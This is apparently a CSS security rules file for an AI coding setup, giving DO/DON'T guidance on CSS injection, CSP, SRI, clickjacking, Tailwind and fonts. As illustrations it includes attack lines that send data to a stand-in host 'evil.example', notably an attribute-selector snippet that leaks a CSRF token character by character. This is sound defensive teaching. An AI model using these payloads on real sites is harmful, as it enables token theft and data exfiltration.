# CSS Security Rules

Aligned with: IEC 62443-4-1 · IEC 62443-4-2 · OWASP Top 10 · CWE Top 25

---

> This file is loaded by `security.md` when CSS or styling code is in scope.
> Global security rules always apply — see `security.md`.
> Astro-specific notes tested with Astro 7.4.7; sanitizer examples tested with negative cases.
> Last reviewed: 2026-11-28

---

## 1. GENERAL RULES

- **NEVER** allow user-supplied input to be injected into CSS without sanitization.
- **NEVER** use `unsafe-inline` in the `style-src` CSP directive — use **nonces** or **hashes**.
- **ALWAYS** load external stylesheets with **Subresource Integrity (SRI)**.
- **NEVER** load fonts, icons, or stylesheets from untrusted third-party origins.
- **ALWAYS** set `frame-ancestors 'none'` in CSP and `X-Frame-Options: DENY` to prevent clickjacking.
- **NEVER** construct CSS class names dynamically from unsanitized user input (Tailwind JIT / CSS-in-JS).
- **NEVER** use CSS `@import` with user-controlled URLs.
- **NEVER** use deprecated browser-specific CSS execution features (`-moz-binding`, `behavior: url()`).
- Run **Semgrep** and **Stylelint** with security rulesets in CI/CD — fail on High/Critical findings.

---

## 2. CSS INJECTION (CWE-79 / CWE-116)

CSS injection occurs when user-supplied data reaches a CSS context unescaped. It enables UI manipulation, data exfiltration via attribute selectors, and clickjacking overlays.

### 2.1 Inline Style Injection

- **NEVER** interpolate user input into `style` attributes or `<style>` blocks.
- **ALWAYS** validate and allowlist CSS property values server-side before rendering.
- Use a dedicated CSS sanitizer — regular expressions are insufficient.

```html
<!-- ✅ DO — server-controlled inline style with allowlisted value -->
<!-- Server validates that `color` is one of: 'red' | 'blue' | 'green' -->
<div style="color: {{ safeColor }};">...</div>

<!-- ❌ DON'T — user input directly in style attribute -->
<div style="color: {{ userInput }};">...</div>
<!-- Attacker input: "red; background: url(https://evil.example/steal?c=" -->

<!-- ❌ DON'T — user input in <style> block -->
<style>
  .user-theme { color: {{ userInput }}; }
</style>
```

```typescript
// ✅ DO — server-side allowlist validation before rendering CSS value
const ALLOWED_COLORS = new Set(['red', 'blue', 'green', 'black', 'white']);

function sanitizeCssColor(input: string): string {
  const trimmed = input.trim().toLowerCase();
  if (ALLOWED_COLORS.has(trimmed)) return trimmed;
  return 'black';   // safe default
}

// ✅ DO — allowlist for CSS property values (hex colors)
function sanitizeHexColor(input: string): string {
  const hex = /^#([0-9a-fA-F]{3}|[0-9a-fA-F]{6})$/.test(input.trim())
    ? input.trim()
    : '#000000';
  return hex;
}

// ❌ DON'T — pass user input to CSS without validation
const style = `color: ${req.query.color}`;   // CSS injection
```

### 2.2 Attribute Selector Data Exfiltration

CSS attribute selectors can be used to exfiltrate sensitive HTML attribute values (CSRF tokens, PINs, hidden field values) character by character — without JavaScript.

```css
/* ❌ ATTACK EXAMPLE — do not implement */
/* Attacker-injected CSS that leaks CSRF token character by character */
input[name="csrf"][value^="a"] { background: url(https://evil.example/leak?c=a); }
input[name="csrf"][value^="b"] { background: url(https://evil.example/leak?c=b); }
/* ... repeated for each character */
```

**Mitigations:**

- **NEVER** allow user-controlled CSS in pages that contain sensitive HTML attributes.
- **ALWAYS** set a strict `style-src` CSP — blocks injected stylesheets and inline styles without nonce/hash.
- **NEVER** place CSRF tokens or sensitive values in HTML attributes accessible to CSS selectors on pages with user-controlled styling.
- Use `<meta>` or JavaScript variables for CSRF tokens — not `<input>` attributes — when user CSS is possible.

### 2.3 `@import` and External URL Injection

- **NEVER** allow user input to influence `@import` URLs.
- **NEVER** allow user input to influence `url()` values in CSS properties (`background`, `cursor`, `list-style`, `content`).
- A `style-src` CSP without `unsafe-inline` blocks injected `@import` in inline styles.

```css
/* ❌ DON'T — user-controlled @import (data exfiltration + style override) */
@import url('https://evil.example/steal?token={{ userInput }}');

/* ❌ DON'T — user-controlled url() (SSRF + data exfiltration) */
.element {
  background: url('{{ userInput }}');
}

/* ✅ DO — only static, trusted URLs in CSS */
@import url('/styles/theme.css');

.element {
  background: url('/assets/images/hero.webp');
}
```

---

## 3. CONTENT SECURITY POLICY — `style-src` (CWE-693)

- **NEVER** use `'unsafe-inline'` in `style-src` — it allows all inline styles, defeating CSP.
- **NEVER** use `'unsafe-hashes'` unless absolutely necessary and only with specific hashes.
- Use **nonces** for SSR (per-request random value applied to `<style>` tags).
- Use **hashes** for static inline styles that never change.
- **ALWAYS** include `style-src 'self'` to restrict external stylesheet origins.

```http
# ✅ DO — strict style-src with nonce (SSR)
Content-Security-Policy:
  style-src 'self' 'nonce-{random_per_request}';

# ✅ DO — strict style-src with hash (static inline style)
Content-Security-Policy:
  style-src 'self' 'sha256-{base64_hash_of_style_content}';

# ✅ DO — allow trusted CDN with SRI (no unsafe-inline needed)
Content-Security-Policy:
  style-src 'self' https://cdn.example.com;

# ❌ DON'T — unsafe-inline defeats CSP for styles
Content-Security-Policy:
  style-src 'self' 'unsafe-inline';

# ❌ DON'T — wildcard origin for styles
Content-Security-Policy:
  style-src *;
```

```html
<!-- ✅ DO — nonce on <style> tag (SSR, nonce injected by server) -->
<style nonce="rAnd0mN0nc3PerRequest">
  .hero { color: #003366; }
</style>

<!-- ✅ DO — nonce on a <link> stylesheet (needed only if style-src does not already allow its origin) -->
<link rel="stylesheet" href="/styles/main.css" nonce="rAnd0mN0nc3PerRequest">

<!-- ❌ DON'T — inline style without nonce (blocked by CSP) -->
<style>
  .hero { color: red; }
</style>

<!-- ❌ DON'T — inline style attribute (requires unsafe-inline or unsafe-hashes) -->
<div style="color: red;">...</div>
```

**Astro:** a plain `<style>` in an `.astro` file is processed (scoped and bundled) — a `nonce` attribute
on it is **silently dropped** (tested with Astro 7.4.7). Use `security.csp` — Astro hashes the styles it
processes, but **not** `<style is:inline>` (tested; see `astro-security.md` Section 4) — or on on-demand
routes `<style is:inline nonce={nonce}>`, which keeps the attribute.

```typescript
// ✅ DO — generate nonce server-side and apply to all style tags
import { randomBytes } from 'node:crypto';

function generateNonce(): string {
  return randomBytes(16).toString('base64');
}

// In middleware — attach nonce to response and locals
const nonce = generateNonce();
context.locals.cspNonce = nonce;

response.headers.set(
  'Content-Security-Policy',
  `style-src 'self' 'nonce-${nonce}'; script-src 'self' 'nonce-${nonce}'; ...`
);
```

---

## 4. EXTERNAL STYLESHEETS & SUBRESOURCE INTEGRITY — SRI (CWE-829)

- **ALWAYS** add `integrity` and `crossorigin="anonymous"` to every external `<link rel="stylesheet">`.
- **ALWAYS** generate SRI hashes from the exact file version you intend to load.
- **NEVER** use a CDN-hosted stylesheet without SRI — supply chain attacks can modify CDN files.
- **NEVER** load stylesheets from origins not in your `style-src` CSP allowlist.
- Regenerate SRI hashes whenever the external resource is updated.

```html
<!-- ✅ DO — external stylesheet with SRI and crossorigin -->
<link
  rel="stylesheet"
  href="https://cdn.example.com/ui/v3.2.1/example-ui.min.css"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"
/>

<!-- ❌ DON'T — external stylesheet without SRI (supply chain risk) -->
<link rel="stylesheet" href="https://cdn.example.com/ui/v3.2.1/example-ui.min.css" />

<!-- ❌ DON'T — stylesheet from untrusted origin -->
<link rel="stylesheet" href="https://random-cdn.example/styles.css" />
```

```bash
# ✅ DO — generate SRI hash (CLI)
curl -s https://cdn.example.com/ui/v3.2.1/example-ui.min.css \
  | openssl dgst -sha384 -binary \
  | openssl base64 -A

# ✅ DO — prefer a bundler plugin that generates SRI hashes at build time
```

```javascript
// ✅ DO — Vite plugin for automatic SRI generation (vite.config.ts)
// Run the dependency checklist (ai-agent-security.md Section 7) and check that the plugin
// supports your Vite major version before adding it.
import { defineConfig } from 'vite';
import { sri }          from 'vite-plugin-sri3';   // named export is `sri` (README of 2.0.0)

export default defineConfig({
  plugins: [sri()],
});
```

**Astro:** Astro does not read `vite.config.ts` — a plugin there is silently ignored (tested with
Astro 7.4.7). Add Vite plugins under `vite: { plugins: [...] }` in `astro.config.mjs`. SRI protects
assets from **other** origins; for assets Astro serves from your own origin, `security.csp` hashes are
the relevant control.

---

## 5. CLICKJACKING & UI REDRESSING (CWE-1021)

Clickjacking embeds your page in a transparent `<iframe>` and overlays a decoy UI — users click your buttons without knowing.

- **ALWAYS** set `frame-ancestors 'none'` in CSP (primary defense).
- **ALWAYS** set `X-Frame-Options: DENY` (fallback for older browsers).
- **NEVER** rely on CSS alone (`z-index`, `pointer-events`) to prevent clickjacking — HTTP headers are required.
- **NEVER** set `frame-ancestors *` or omit the directive.

```http
# ✅ DO — prevent all framing
Content-Security-Policy: frame-ancestors 'none';
X-Frame-Options: DENY

# ✅ DO — allow framing only by same origin (e.g., for embedded dashboards)
Content-Security-Policy: frame-ancestors 'self';
X-Frame-Options: SAMEORIGIN

# ✅ DO — allow framing only by specific trusted origins
Content-Security-Policy: frame-ancestors 'self' https://trusted.example.com;

# ❌ DON'T — no frame restriction
# (omitting frame-ancestors / X-Frame-Options entirely)

# ❌ DON'T — allow all origins to frame your page
Content-Security-Policy: frame-ancestors *;
```

```css
/* ❌ DON'T — CSS alone is NOT a clickjacking defense */
body {
  pointer-events: none;   /* attacker can override this */
  z-index: 9999;          /* does not prevent iframe embedding */
}

/* ✅ DO — use HTTP headers (above) as the actual defense */
/* CSS z-index / pointer-events are for layout only, not security */
```

---

## 6. DYNAMIC CLASS NAMES & TAILWIND JIT (CWE-79 / CWE-116)

Tailwind's JIT compiler and CSS-in-JS libraries generate styles from class names at build time or runtime. User-controlled class names can inject arbitrary styles or break layout.

- **NEVER** construct Tailwind class names via string interpolation from user input.
- **ALWAYS** use a static lookup table to map user values to predefined class names.
- **NEVER** pass user input directly to CSS-in-JS `css()` / `styled()` functions.
- Force-generate programmatically used classes explicitly — never for user-controlled values. Tailwind v4:
  `@source inline(...)` in CSS; the v3 `safelist` config option is not supported in v4.
- **NEVER** use Tailwind arbitrary values (e.g., `bg-[url(https://evil.example)]`) with user input.

```typescript
// ✅ DO — static lookup table (Tailwind)
const COLOR_CLASSES: Record<string, string> = {
  red:   'bg-red-500 text-white',
  blue:  'bg-blue-600 text-white',
  green: 'bg-green-500 text-white',
};

function getColorClass(userColor: string): string {
  // Object.hasOwn: a plain `COLOR_CLASSES[userColor] ?? …` returns inherited members for keys
  // such as "constructor", "__proto__" or "toString" — the fallback never applies
  return Object.hasOwn(COLOR_CLASSES, userColor) ? COLOR_CLASSES[userColor] : COLOR_CLASSES['blue'];
}

// Usage
const className = getColorClass(req.query.color as string);
// → 'bg-blue-600 text-white' (always a static, predefined string)

// ❌ DON'T — dynamic class name from user input
const className = `bg-${userInput}-500`;   // attacker: "red-500 bg-[url(evil.example)]"

// ❌ DON'T — arbitrary Tailwind value from user input
const className = `bg-[${userColor}]`;    // attacker: "url(https://evil.example/steal?c=...)"
```

```typescript
// ✅ DO — CSS-in-JS: allowlist values before passing to styled component
import { css } from '@emotion/react';

const ALLOWED_SIZES = ['sm', 'md', 'lg'] as const;
type Size = typeof ALLOWED_SIZES[number];

const SIZE_MAP: Record<Size, string> = {
  sm: '0.875rem',
  md: '1rem',
  lg: '1.25rem',
};

function buildButtonStyle(userSize: string) {
  const size: Size = ALLOWED_SIZES.includes(userSize as Size)
    ? (userSize as Size)
    : 'md';

  // ✅ DO — only allowlisted, static values reach CSS-in-JS
  return css`
    font-size: ${SIZE_MAP[size]};
    padding: 0.5rem 1rem;
  `;
}

// ❌ DON'T — user input directly in CSS-in-JS template literal
const style = css`font-size: ${req.query.size};`;   // CSS injection
```

```css
/* ✅ DO — Tailwind v4: force-generate programmatic (non-user) classes in CSS */
@import "tailwindcss";
@source inline("bg-red-500 bg-blue-600 bg-green-500");
/* ❌ NEVER derive these lists from user input */
```

```javascript
// Tailwind v3 only — v4 ignores `safelist` and no longer auto-detects tailwind.config.js
// ✅ DO — tailwind.config.js: safelist for programmatic (non-user) classes only
/** @type {import('tailwindcss').Config} */
module.exports = {
  safelist: [
    'bg-red-500',
    'bg-blue-600',
    'bg-green-500',
    // ❌ NEVER add user-controlled patterns here:
    // { pattern: /bg-.+/ }   // too broad — includes arbitrary values
  ],
  content: ['./src/**/*.{html,ts,astro,tsx}'],
};
```

---

## 7. CSS CUSTOM PROPERTIES (CSS VARIABLES) (CWE-116)

CSS custom properties (`--var-name`) can be set via inline styles or JavaScript. If user input controls their values, attackers can override layout, colors, or trigger resource loads.

- **NEVER** set CSS custom properties from unsanitized user input.
- **ALWAYS** validate custom property values against an allowlist before applying.
- **NEVER** use custom properties in `url()`, `content`, or `counter` contexts with user data.
- Scope custom properties to the component — avoid global `:root` overrides from user input.

```typescript
// ✅ DO — validate custom property value before setting
const ALLOWED_ACCENT_COLORS = /^#([0-9a-fA-F]{3}|[0-9a-fA-F]{6})$/;

function setUserTheme(element: HTMLElement, userColor: string): void {
  if (ALLOWED_ACCENT_COLORS.test(userColor)) {
    element.style.setProperty('--accent-color', userColor);
  } else {
    element.style.setProperty('--accent-color', '#003366');   // safe default
  }
}

// ❌ DON'T — user input directly as custom property value
element.style.setProperty('--accent-color', userInput);
// Attacker: "red; --other-var: url(https://evil.example/steal?x="
```

```css
/* ✅ DO — scope custom properties to component, not :root */
.card {
  --card-bg: #ffffff;
  --card-border: #cccccc;
  background: var(--card-bg);
  border-color: var(--card-border);
}

/* ❌ DON'T — global custom properties overridable by injected styles */
:root {
  --app-bg: var(--user-controlled-value);   /* user can set this via inline style on :root */
}
```

---

## 8. `@font-face` & EXTERNAL FONT SECURITY (CWE-829 / CWE-20)

- **NEVER** load fonts from untrusted third-party origins.
- **ALWAYS** self-host fonts or use a trusted, SRI-protected CDN.
- **ALWAYS** add `font-src` to your CSP — restrict to `'self'` and explicitly allowlisted origins.
- **NEVER** allow user input to influence `@font-face` `src` URLs.
- Validate font file MIME types server-side if fonts are user-uploadable.

```css
/* ✅ DO — self-hosted font */
@font-face {
  font-family: 'exampleText';
  src: url('/fonts/exampleText-Regular.woff2') format('woff2'),
       url('/fonts/exampleText-Regular.woff')  format('woff');
  font-display: swap;
}

/* ✅ DO — trusted CDN font with SRI (via <link> in HTML, not @import in CSS) */
/* Use <link rel="stylesheet" integrity="..." crossorigin="anonymous"> in HTML */

/* ❌ DON'T — font from untrusted origin */
@font-face {
  font-family: 'CustomFont';
  src: url('https://random-fonts.example/custom.woff2') format('woff2');
}

/* ❌ DON'T — user-controlled font URL */
@font-face {
  font-family: 'UserFont';
  src: url('{{ userFontUrl }}') format('woff2');   /* SSRF + malicious font */
}
```

```http
# ✅ DO — restrict font origins in CSP
Content-Security-Policy:
  font-src 'self';   # self-host fonts — a font CDN receives every visitor's IP (privacy-gdpr.md)

# ❌ DON'T — allow all font origins
Content-Security-Policy:
  font-src *;
```

---

## 9. ANIMATION, TIMING & SIDE-CHANNEL AWARENESS (CWE-208)

CSS animations and rendering timing can be abused for side-channel attacks (e.g., inferring visited URLs, fingerprinting GPU/hardware). These are primarily browser-level concerns, but developers should be aware.

- **NEVER** use `:visited` pseudo-class to expose visited link state to JavaScript or external CSS.
- **NEVER** use CSS timing (animation duration, `transition`) to encode or leak sensitive server-side state.
- **ALWAYS** set `Referrer-Policy: strict-origin-when-cross-origin` — prevents URL leakage via CSS resource requests.
- Avoid CSS features that trigger per-character rendering differences when rendering user-controlled text (potential timing oracle).
- Prefer `prefers-reduced-motion` media query — reduces attack surface of animation-based side channels.

```css
/* ✅ DO — respect prefers-reduced-motion (accessibility + reduced side-channel surface) */
@media (prefers-reduced-motion: reduce) {
  *,
  *::before,
  *::after {
    animation-duration:   0.01ms !important;
    animation-iteration-count: 1 !important;
    transition-duration:  0.01ms !important;
    scroll-behavior:      auto   !important;
  }
}

/* ❌ DON'T — encode server-side state in animation timing */
/* (e.g., animation-duration: {{ secretValue }}ms — timing oracle) */
.secret-indicator {
  animation-duration: {{ serverSideSecret }}ms;   /* leaks secret via timing */
}

/* ❌ DON'T — use :visited to expose browsing history to CSS resource requests */
a:visited {
  background: url('https://tracker.example.com/visited?url={{ href }}');   /* history leak */
}
```

---

## 10. PRINT STYLESHEETS & MEDIA QUERY LEAKS

- **NEVER** include sensitive data in print stylesheets that is not shown on screen — print output is not access-controlled.
- **NEVER** use media queries to conditionally load resources based on sensitive device state (screen size, color scheme) in ways that leak user information to third parties.
- **ALWAYS** ensure `@media print` does not reveal hidden UI elements containing sensitive data.

```css
/* ❌ DON'T — reveal hidden sensitive data in print */
@media print {
  .hidden-admin-panel { display: block; }   /* printed even if hidden on screen */
  .secret-api-key     { display: block; }
}

/* ✅ DO — explicitly hide sensitive sections in print */
@media print {
  .admin-controls,
  .session-token,
  .api-credentials {
    display: none !important;
  }
}
```

---

## 11. TAILWIND & CSS FRAMEWORK CONFIGURATION SECURITY

- **NEVER** commit `tailwind.config.js` with user-controlled plugin names or dynamic `require()` calls.
- **NEVER** use `@apply` with user-controlled class names in server-side CSS generation.
- Keep Tailwind and PostCSS updated — check for CVEs in the plugin ecosystem.
- **NEVER** use PostCSS plugins from unvetted sources — they execute at build time with full Node.js privileges.
- Tailwind v4 is configured in CSS (`@theme`, `@plugin`, `@source`); a JavaScript config is loaded only
  via `@config` — the same rules apply to whatever `@plugin` / `@config` reference.

```javascript
// Tailwind v3 (in v4 load it explicitly with @config, or move the settings to CSS)
// ✅ DO — safe tailwind.config.js (static, auditable)
/** @type {import('tailwindcss').Config} */
module.exports = {
  content: ['./src/**/*.{html,ts,astro,tsx,jsx}'],
  theme: {
    extend: {
      colors: {
        example: {
          teal:  '#009999',
          petrol: '#005F6E',
        },
      },
    },
  },
  plugins: [
    require('@tailwindcss/forms'),       // ✅ vetted official plugin
    require('@tailwindcss/typography'),  // ✅ vetted official plugin
  ],
};

// ❌ DON'T — dynamic plugin loading from user input
const pluginName = req.query.plugin;
module.exports = {
  plugins: [require(pluginName)],   // arbitrary code execution at build time
};
```

---

## 12. AI-ASSISTED CODE — CSS SPECIFIC

- AI may suggest `style="color: {{ userInput }}"` — **always** validate against an allowlist first.
- AI may omit SRI on external `<link>` tags — **always** add `integrity` and `crossorigin`.
- AI may suggest `'unsafe-inline'` in `style-src` — **always** use nonces or hashes instead.
- AI may generate dynamic Tailwind classes via string interpolation — **always** use a lookup table.
- AI may omit `frame-ancestors` in CSP — **always** include it.
- AI may suggest loading Google Fonts via `@import` in CSS — **always** use `<link>` with SRI in HTML.
- AI may omit `font-src` in CSP — **always** restrict font origins explicitly.
- AI may suggest `@font-face` with user-controlled URLs — **always** use static, self-hosted paths.
- Record AI assistance in version control, not in code comments: a `Co-Authored-By:` trailer naming
  the AI tool on commits with AI-generated changes, never stripped or blocked (`security.md` Section 4).

---

## 13. ABSOLUTE DON'TS — CSS

| ❌ Never Do | Reason |
| --- | --- |
| `style="{{ userInput }}"` without allowlist | CSS injection (CWE-116) |
| `style-src 'unsafe-inline'` in CSP | Defeats CSP for styles (CWE-693) |
| External `<link>` without `integrity` + `crossorigin` | Supply chain attack (CWE-829) |
| `@import url('{{ userInput }}')` | CSS injection + data exfiltration (CWE-116) |
| `background: url('{{ userInput }}')` | SSRF + data exfiltration (CWE-918) |
| Dynamic Tailwind class from user input | Arbitrary style injection (CWE-116) |
| `bg-[{{ userInput }}]` Tailwind arbitrary value | CSS injection via JIT (CWE-116) |
| CSS custom property from unsanitized input | Style override + exfiltration (CWE-116) |
| `@font-face` with user-controlled `src` | SSRF + malicious font (CWE-829) |
| `font-src *` in CSP | Unrestricted font loading (CWE-829) |
| No `frame-ancestors` / `X-Frame-Options` | Clickjacking (CWE-1021) |
| `frame-ancestors *` | Clickjacking from any origin (CWE-1021) |
| `:visited` with external resource URL | Browsing history leak (CWE-200) |
| `animation-duration: {{ serverSecret }}ms` | Timing side-channel (CWE-208) |
| `@media print { .hidden { display: block } }` | Sensitive data in print output (CWE-200) |
| PostCSS/Tailwind plugins from unvetted sources | Build-time code execution (CWE-506) |
| `style-src *` in CSP | Unrestricted style injection (CWE-693) |
| `-moz-binding` / `behavior: url()` | Legacy CSS code execution |
| `@apply` with user-controlled class names | CSS injection via PostCSS (CWE-116) |
| Sensitive data in CSS comments in production | Information disclosure (CWE-615) |

---

*Maintained by: H2FSpawn*
*Aligned with: IEC 62443-4-1 · IEC 62443-4-2 · OWASP Top 10 · CWE Top 25*
